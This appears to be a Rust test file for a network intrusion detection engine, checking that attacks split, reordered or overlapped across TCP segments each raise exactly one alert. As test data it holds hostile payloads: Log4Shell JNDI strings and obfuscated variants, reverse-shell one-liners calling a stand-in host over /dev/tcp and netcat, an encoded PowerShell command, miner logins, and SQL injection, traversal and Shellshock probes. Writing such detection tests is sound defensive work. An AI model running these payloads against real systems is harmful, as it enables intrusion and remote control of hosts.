//! Attacks split over TCP segments. However a stream is cut up and whatever
//! order it arrives in, each attack must raise exactly one alert.

use ids_core::config::DetectConfig;
use ids_core::Alert;
use ids_detect::{load_rules, Engine, RuleSet};
use ids_net::{http, tls};
use ids_net::{AppLayer, Packet, TcpFlags, Transport};

const ISN: u32 = u32::MAX - 20; // wraps around within every stream

fn shipped() -> RuleSet {
    let rules = concat!(env!("CARGO_MANIFEST_DIR"), "/../../rules").into();
    load_rules(&[rules], &DetectConfig::default().vars).unwrap()
}

/// The shipped network rules without their rate limits, which would hide a
/// second alert for the same thing.
fn unlimited() -> RuleSet {
    let yaml = include_str!("../../../rules/network.yaml");
    let kept: Vec<&str> = yaml.lines().filter(|l| !l.trim_start().starts_with("threshold:")).collect();
    let mut set = RuleSet::default();
    set.add_yaml(&kept.join("\n"), "test", &DetectConfig::default().vars).unwrap();
    set
}

fn rule(network: &str) -> RuleSet {
    let mut set = RuleSet::default();
    let yaml = format!("- {{ id: T, title: t, severity: low, network: {network} }}");
    set.add_yaml(&yaml, "test", &Default::default()).unwrap();
    set
}

fn packet(port: u16, seq: u32, flags: u8, data: &[u8], n: usize) -> Packet {
    Packet {
        ts: ids_core::util::secs_to_ts(1_767_225_600.0 + n as f64 / 1000.0),
        src_ip: [203, 0, 113, 9].into(),
        dst_ip: [10, 0, 0, 10].into(),
        transport: Transport::Tcp,
        src_port: 40_000,
        dst_port: port,
        tcp_flags: TcpFlags(flags),
        tcp_seq: seq,
        ttl: 64,
        wire_len: 54 + data.len(),
        payload: data.to_vec(),
        payload_missing: 0,
        app: match tls::parse_client_hello(data) {
            tls::Parsed::Hello(h) => AppLayer::Tls(h),
            _ => http::parse(data).map_or(AppLayer::None, AppLayer::Http),
        },
    }
}

/// Sends a SYN and then `parts` of `stream`, given as (start, end) offsets.
fn send(rules: &RuleSet, port: u16, stream: &[u8], parts: &[(usize, usize)]) -> Vec<Alert> {
    let mut engine = Engine::new(&DetectConfig::default(), rules.clone()).unwrap();
    let mut out = Vec::new();
    engine.process_packet(&packet(port, ISN, TcpFlags::SYN, b"", 0), &mut out);
    for (n, &(a, b)) in parts.iter().enumerate() {
        let seq = ISN.wrapping_add(1 + a as u32);
        engine.process_packet(&packet(port, seq, TcpFlags::ACK, &stream[a..b], n + 1), &mut out);
    }
    assert_eq!(count(&out, "BHV-TCP-OVERLAP"), 0, "nothing was resent differently: {parts:?}");
    out
}

/// The ways an attacker, or the network, can cut up a stream.
fn deliveries(len: usize) -> Vec<(String, Vec<(usize, usize)>)> {
    let pieces = |n: usize| (0..len).step_by(n).map(|a| (a, len.min(a + n))).collect::<Vec<_>>();
    let mut all = vec![("whole".to_string(), vec![(0, len)])];
    for cut in 1..len {
        all.push((format!("cut at {cut}"), vec![(0, cut), (cut, len)]));
        all.push((format!("cut at {cut}, swapped"), vec![(cut, len), (0, cut)]));
        all.push((format!("cut at {cut}, overlapping"), vec![(0, cut), (cut / 2, len)]));
    }
    for n in [1, 2, 3, 7] {
        let mut p = pieces(n);
        all.push((format!("{n} at a time"), p.clone()));
        all.push((format!("{n} at a time, each twice"), p.iter().flat_map(|&x| [x, x]).collect()));
        p.reverse();
        all.push((format!("{n} at a time, backwards"), p));
    }
    all
}

fn count(alerts: &[Alert], id: &str) -> usize {
    alerts.iter().filter(|a| a.rule_id == id).count()
}

#[test]
fn attacks_split_any_way_alert_once() {
    let rules = shipped();
    let attacks: [(&str, u16, &str); 12] = [
        ("NET-1014", 9200, "user=${jndi:ldap://203.0.113.5/a}"),
        ("NET-1014", 9200, "user=${${lower:j}${lower:n}di:ldap://203.0.113.5/a}"),
        ("NET-1014", 9200, "user=${j${::-n}di:rmi://203.0.113.5/a}"),
        ("NET-1014", 9200, "user=%24%7B%24%7Blower:j%7Dndi%3Aldap%3A//203.0.113.5/a%7D"),
        ("NET-1014", 9200, "user=${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://203.0.113.5/a}"),
        ("NET-1014", 9200, "user=${j${::-}ndi:rmi://203.0.113.5/a}"),
        ("NET-1050", 4444, "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"),
        ("NET-1050", 4444, "nc -v -e /bin/sh 203.0.113.5 4444"),
        ("NET-1050", 4444, "python3 -c 'import socket,subprocess;s=socket.socket();subprocess.call()'"),
        ("NET-1051", 4444, "powershell.exe -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"),
        ("NET-1052", 3333, r#"{"id":1,"method":"login","params":{"login":"x","agent":"xmrig/6"}}"#),
        ("NET-1052", 3333, r#"{"id":1,"method": "mining.subscribe", "params":[]}"#),
    ];
    for (id, port, attack) in attacks {
        let stream = [b"some earlier data\n", attack.as_bytes(), b"\nand more after it\n"].concat();
        for (how, parts) in deliveries(stream.len()) {
            let alerts = send(&rules, port, &stream, &parts);
            // Every segment is also checked alone, so one that resends the
            // whole attack alerts again, as it always has.
            let mut expected = 1;
            if how.ends_with("overlapping") {
                let alone = |p: &&(usize, usize)| count(&send(&rules, port, &stream, &[**p]), id) > 0;
                expected = parts.iter().filter(alone).count().max(1);
                if id == "NET-1052" {
                    expected = 1; // limited to one an hour
                }
            }
            assert_eq!(count(&alerts, id), expected, "{id} {attack:?}, {how}");
        }
    }
}

/// `attack` must alert once, however the stream is delivered.
fn check_requests(id: &str, stream: &[u8]) {
    let rules = unlimited();
    for (how, parts) in deliveries(stream.len()) {
        let alone = |p: &&(usize, usize)| count(&send(&rules, 80, stream, &[**p]), id) > 0;
        let expected = match how.ends_with("overlapping") || how.ends_with("twice") {
            true => parts.iter().filter(alone).count().max(1),
            false => 1,
        };
        let n = count(&send(&rules, 80, stream, &parts), id);
        assert_eq!(n, expected, "{id} {:?}, {how}", String::from_utf8_lossy(stream));
    }
}

#[test]
fn split_requests_alert_once_for_the_request_line_and_headers() {
    let get = |uri: &str, headers: &str| format!("GET {uri} HTTP/1.1\r\nHost: a\r\n{headers}\r\n");
    for (id, request) in [
        ("NET-1004", get("/", "User-Agent: sqlmap/1.7\r\n")),
        ("NET-1010", get("/?q=1+UNION+SELECT+x", "")),
        ("NET-1011", get("/../../b", "")),
        ("NET-1012", get("/?q=;wget+x", "")),
        ("NET-1013", get("/?q=<script>x", "")),
        ("NET-1015", get("/", "X: () { :;}; id\r\n")),
        ("NET-1016", get("/.git/config", "")),
        ("NET-1017", get("/a.php?cmd=x", "")),
        ("NET-1021", get("/", "Authorization: Basic eA==\r\n")),
        ("NET-1053", get("/a.exe", "")),
    ] {
        check_requests(id, request.as_bytes());
        check_requests(id, request.replace("\r\n", "\n").as_bytes());
    }
    let chunked = b"POST /.git/config HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\n2\r\nab\r\n0\r\n\r\n";
    check_requests("NET-1016", chunked);
}

#[test]
fn split_requests_alert_once_for_the_body() {
    for request in [
        "POST /p HTTP/1.1\r\nContent-Length: 14\r\n\r\nip=1;cat+/etc/x",
        "POST /p HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\n6\r\nip=1;c\r\n4\r\nat+x\r\n0\r\n\r\n",
        // Fewer bytes than announced, so that it never completes.
        "POST /p HTTP/1.1\r\nContent-Length: 9000\r\n\r\nip=1;cat /x",
    ] {
        let mut parts = Vec::new();
        for cut in 1..request.len() {
            parts.push(vec![(0, cut), (cut, request.len())]);
        }
        parts.push(vec![(0, request.len())]);
        parts.push((0..request.len()).map(|i| (i, i + 1)).collect());
        for parts in parts {
            let mut engine = Engine::new(&DetectConfig::default(), unlimited()).unwrap();
            let mut out = Vec::new();
            for (n, &(a, b)) in parts.iter().enumerate() {
                let p = packet(80, 1 + a as u32, TcpFlags::ACK, &request.as_bytes()[a..b], n);
                engine.process_packet(&p, &mut out);
            }
            let end = packet(80, 1 + request.len() as u32, TcpFlags::ACK | TcpFlags::FIN, b"", parts.len());
            engine.process_packet(&end, &mut out);
            assert_eq!(count(&out, "NET-1012"), 1, "{request:?} in {} parts, first {:?}", parts.len(), parts[0]);
        }
    }
}

#[test]
fn every_pipelined_request_is_inspected() {
    let stream = b"GET /ok HTTP/1.1\r\n\r\nGET /.git/config HTTP/1.1\r\n\r\nGET /../.. HTTP/1.1\r\n\r\nGET /.git/HEAD HTTP/1.1\r\n\r\n";
    for (how, parts) in deliveries(stream.len()) {
        if how.ends_with("overlapping") || how.ends_with("twice") {
            continue;
        }
        let out = send(&unlimited(), 80, stream, &parts);
        assert_eq!((count(&out, "NET-1016"), count(&out, "NET-1011")), (2, 1), "{how}");
    }
}

#[test]
fn split_client_hellos_alert_once() {
    let hello = tls::build_client_hello(Some("a.duckdns.org"), &[b"h2"], 0);
    check_requests("NET-1071", &hello);
    // After STARTTLS.
    let stream = [b"STARTTLS\r\n".to_vec(), hello].concat();
    for cut in 11..stream.len() {
        let parts = [(0, 10), (10, cut), (cut, stream.len())];
        assert_eq!(count(&send(&unlimited(), 25, &stream, &parts), "NET-1071"), 1, "cut at {cut}");
    }
}

#[test]
fn a_decoy_segment_is_reported() {
    // The target drops the decoy (say its TTL is too low to arrive) and reads
    // the segment resent in its place.
    let run = |cfg: &DetectConfig| {
        let mut engine = Engine::new(cfg, unlimited()).unwrap();
        let mut out = Vec::new();
        for (n, (seq, data)) in
            [(1, "GET /.git/con"), (14, "tacts HTTP/1.1"), (14, "fig HTTP/1.1\r\n"), (14, "fig HTTP/1.1\r\n")]
                .iter()
                .enumerate()
        {
            engine.process_packet(&packet(80, *seq, TcpFlags::ACK, data.as_bytes(), n), &mut out);
        }
        out
    };
    let mut cfg = DetectConfig::default();
    let out = run(&cfg);
    assert_eq!(count(&out, "BHV-TCP-OVERLAP"), 1, "once per pair of hosts");
    let a = out.iter().find(|a| a.rule_id == "BHV-TCP-OVERLAP").unwrap();
    assert_eq!((a.src_ip, a.dst_port), (Some([203, 0, 113, 9].into()), Some(80)));
    assert_eq!(a.details["first"], "tacts HTTP/1.1");
    assert!(a.details["again"].as_str().unwrap().starts_with("fig HTTP/1.1"));
    cfg.tcp_overlap.enabled = false;
    assert_eq!(count(&run(&cfg), "BHV-TCP-OVERLAP"), 0);
}

#[test]
fn split_requests_reach_threat_intel() {
    let dir = std::env::temp_dir().join(format!("ids-reassembly-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("bad.txt"), "evil.example\n").unwrap();
    let toml = format!("[[intel.lists]]\nname = 'bad'\npath = '{}'", dir.join("bad.txt").display());
    let cfg: DetectConfig = toml::from_str(&toml).unwrap();
    let stream = b"GET /a HTTP/1.1\r\nHost: www.evil.example\r\n\r\n";
    for cut in 1..stream.len() {
        let mut engine = Engine::new(&cfg, RuleSet::default()).unwrap();
        let mut out = Vec::new();
        for (n, (a, b)) in [(0, cut), (cut, stream.len())].into_iter().enumerate() {
            engine.process_packet(&packet(80, a as u32, TcpFlags::ACK, &stream[a..b], n), &mut out);
        }
        assert_eq!(count(&out, "INTEL-DOMAIN"), 1, "cut at {cut}");
        assert_eq!(engine.snapshot().http_requests, 1, "cut at {cut}");
    }
    std::fs::remove_dir_all(&dir).unwrap();
}

#[test]
fn a_split_match_is_found_deep_in_a_stream() {
    let rules = shipped();
    for before in [500, 512, 513, 1400, 30_000] {
        let stream = [vec![b'.'; before], b"x=${jndi:ldap://e/a}".to_vec(), vec![b'.'; 3000]].concat();
        for cut in before..before + 20 {
            let mut parts: Vec<_> = (0..cut).step_by(1000).map(|a| (a, cut.min(a + 1000))).collect();
            parts.extend((cut..stream.len()).step_by(1000).map(|a| (a, stream.len().min(a + 1000))));
            assert_eq!(count(&send(&rules, 9200, &stream, &parts), "NET-1014"), 1, "{before} bytes, cut at {cut}");
        }
    }
}

#[test]
fn every_occurrence_counts() {
    // As a brute-force threshold needs: three logins on one connection.
    let rules = rule("{ proto: tcp, content: 'PASS ', min_payload: 6 }");
    let stream = b"USER a\r\nPASS one\r\nUSER a\r\nPASS two\r\nUSER a\r\nPASS three\r\n";
    for (how, parts) in deliveries(stream.len()) {
        let n = count(&send(&rules, 21, stream, &parts), "T");
        // One alert per segment at most, as always; a resent one counts again.
        let most = if parts.len() <= 2 { parts.len() } else { 3 * (1 + usize::from(how.ends_with("twice"))) };
        assert!(n >= 1 && n <= most, "{n} alerts, {how}");
        if how.starts_with("1 at a time") {
            assert_eq!(n, 3, "{how}");
        }
    }
}

#[test]
fn payload_conditions_apply_to_the_stream() {
    let split = |r: &str, stream: &[u8], cut| count(&send(&rule(r), 80, stream, &[(0, cut), (cut, stream.len())]), "T");
    assert_eq!(split("{ proto: tcp, content: [alpha, beta] }", b"alpha beta", 6), 1, "one in each");
    assert_eq!(split("{ proto: tcp, content: 'SeCrEt', nocase: true }", b"a sEcReT b", 5), 1);
    assert_eq!(split("{ proto: tcp, content: SeCrEt }", b"a sEcReT b", 5), 0);
    assert_eq!(split("{ proto: tcp, regex: '^GO now' }", b"GO now", 3), 1, "the start of the stream");
    assert_eq!(split("{ proto: tcp, content: needle, max_payload: 8 }", b"a needle here", 5), 0);
    assert_eq!(split("{ proto: tcp, dst_port: 81, content: needle }", b"a needle here", 5), 0);
    assert_eq!(split("{ proto: tcp, content: absent }", b"a needle here", 5), 0);

    // `^` is the start of the stream, not of the bytes we happen to keep.
    let stream = [vec![b'x'; 1000], b"yy".to_vec()].concat();
    let parts = [(0, 600), (600, 1000), (1000, 1002)];
    assert_eq!(count(&send(&rule("{ proto: tcp, regex: '^x+y' }"), 80, &stream, &parts), "T"), 0);

    // Already matched in one segment: the next must not report it again.
    let stream = [vec![b'.'; 100], b"needle".to_vec(), vec![b'.'; 2000]].concat();
    let r = "{ proto: tcp, content: needle, min_payload: 600 }";
    assert_eq!(count(&send(&rule(r), 80, &stream, &[(0, 1000), (1000, 2106)]), "T"), 1);
    let backwards: Vec<u8> = stream.iter().rev().copied().collect();
    let r = "{ proto: tcp, content: eldeen, min_payload: 600 }";
    assert_eq!(count(&send(&rule(r), 80, &backwards, &[(0, 1000), (1000, 2106)]), "T"), 1);
}

#[test]
fn streams_go_with_their_flow() {
    let cfg = DetectConfig::default();
    let mut engine = Engine::new(&cfg, RuleSet::default()).unwrap();
    let mut out = Vec::new();
    engine.process_packet(&packet(80, 100, TcpFlags::ACK, b"data", 0), &mut out);
    assert_eq!(engine.snapshot().tracked["streams"], 1);
    let later = (cfg.flow_timeout_secs as usize + 5) * 1000;
    engine.process_packet(&packet(81, 100, TcpFlags::ACK, b"", later), &mut out);
    assert_eq!(engine.snapshot().tracked["streams"], 0);
}

#[test]
fn connections_and_directions_are_separate() {
    let rules = rule("{ proto: tcp, content: needle }");
    let mut engine = Engine::new(&DetectConfig::default(), rules).unwrap();
    let mut out = Vec::new();
    let a = packet(80, 100, TcpFlags::ACK, b"nee", 1);
    let b = packet(80, 103, TcpFlags::ACK, b"dle", 2);
    engine.process_packet(&a, &mut out);
    engine.process_packet(&Packet { src_port: 40_001, ..b.clone() }, &mut out);
    let reply = Packet { src_ip: b.dst_ip, dst_ip: b.src_ip, src_port: b.dst_port, dst_port: b.src_port, ..b.clone() };
    engine.process_packet(&reply, &mut out);
    assert!(out.is_empty());
    engine.process_packet(&b, &mut out);
    let a = out.iter().find(|a| a.rule_id == "T").expect("the real continuation");
    assert_eq!(a.details["payload_excerpt"], "needle");
    assert_eq!(a.details["reassembled"], true);
}
